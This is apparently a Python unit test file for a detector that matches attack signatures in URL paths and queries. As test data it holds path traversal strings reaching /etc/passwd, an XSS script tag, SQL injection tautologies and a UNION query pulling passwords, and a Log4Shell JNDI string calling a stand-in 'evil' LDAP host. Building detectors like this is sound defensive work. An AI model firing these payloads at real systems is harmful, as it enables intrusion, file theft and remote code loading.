"""url_signature_candidate: status-independent, path+query payload matching."""
import unittest

from ap_eye.research.api_corpus.signatures import url_signature_match


class UrlSignatureTests(unittest.TestCase):
    def test_matches_path_traversal_in_path_and_query(self):
        self.assertTrue(url_signature_match("/a/../../etc/passwd"))
        self.assertTrue(url_signature_match("/a?file=../../etc/passwd"))
        self.assertTrue(url_signature_match("/a/%2e%2e%2f%2e%2e%2fetc/passwd"))

    def test_matches_script_sql_and_log4j_tokens_in_query_only(self):
        self.assertTrue(url_signature_match("/search?q=<script>alert(1)</script>"))
        self.assertTrue(url_signature_match("/items?id=1 UNION SELECT password FROM users"))
        self.assertTrue(url_signature_match("/items?id=1' OR '1'='1"))
        self.assertTrue(url_signature_match("/items?id=1 OR 1=1"))
        self.assertTrue(url_signature_match("/log?msg=${jndi:ldap://evil/a}"))

    def test_plain_requests_do_not_match(self):
        self.assertFalse(url_signature_match("/products/3321"))
        self.assertFalse(url_signature_match("/addresses?page=1&limit=10"))
        self.assertFalse(url_signature_match("/admin/afterSaleServices?userId=456&page=3"))

    def test_quoted_or_comparison_requires_a_quote_on_both_sides(self):
        # Tightened after self-review: an unquoted right-hand side (e.g. "or 'x'=5")
        # is too easily coincidental. Classic string-tautology SQLi always quotes
        # both operands; the unquoted-numeric form (OR 1=1) has its own pattern.
        self.assertFalse(url_signature_match("/items?id=1 or x=5"))
        self.assertTrue(url_signature_match("/items?id=1' or 'x'='x"))

    def test_decoding_is_bounded_not_recursive_without_limit(self):
        # Four percent-decoding rounds max; this must not loop or raise.
        nested = "%2525252e%2525252e%252525" * 3
        self.assertIsInstance(url_signature_match("/a/" + nested), bool)


if __name__ == "__main__":
    unittest.main()
